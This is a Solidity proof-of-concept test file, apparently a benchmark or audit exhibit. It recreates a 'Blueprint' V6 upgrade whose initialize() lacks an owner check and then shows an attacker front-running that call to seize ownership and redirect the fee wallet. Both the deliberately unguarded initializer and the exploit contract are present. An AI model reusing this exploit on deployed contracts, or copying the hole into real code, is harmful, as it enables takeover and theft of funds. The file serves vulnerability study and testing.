// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// BlueprintV6-style upgrade target: initialize() uses reinitializer(6) but has no
// onlyOwner guard, exactly as the report describes for the V5 -> V6 upgrade path.
contract BlueprintV6Impl_199_L06b2_r4 is Blueprint {
    function initialize() public reinitializer(6) {
        __Ownable_init(msg.sender);
        VERSION = "6.0.0";
        __EIP712_init(SIGNING_DOMAIN(), VERSION);
        __UUPSUpgradeable_init();
    }

    function SIGNING_DOMAIN() public pure returns (string memory) {
        return "app.crestal.network";
    }
}

contract Exploit_199_L06b2_r4 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        // Admin prepares the V5 -> V6 upgrade: deploys the new implementation.
        // (Also performs the real UUPS upgrade call on the protocol.)
        BlueprintV6Impl_199_L06b2_r4 v6 = new BlueprintV6Impl_199_L06b2_r4();
        blueprint.upgradeToAndCall(address(v6), "");

        // Attacker front-runs the wiring: initialize() has no onlyOwner, so an
        // unprivileged caller can claim ownership of the upgrade target.
        bytes memory data = abi.encodeWithSelector(BlueprintV6Impl_199_L06b2_r4.initialize.selector);
        bool ok = _bypass("attackerInitializesUpgradeTarget", address(v6), data);
        assertTrue(ok, "reinitialize failed");

        assertEq(v6.owner(), attacker, "attacker did not become owner");

        // Attacker confirms ownership with an onlyOwner setter on the upgrade target.
        vm.prank(attacker);
        v6.setFeeCollectionWalletAddress(address(0x1234));
        assertEq(v6.feeCollectionWalletAddress(), address(0x1234), "onlyOwner call failed");
    }
}
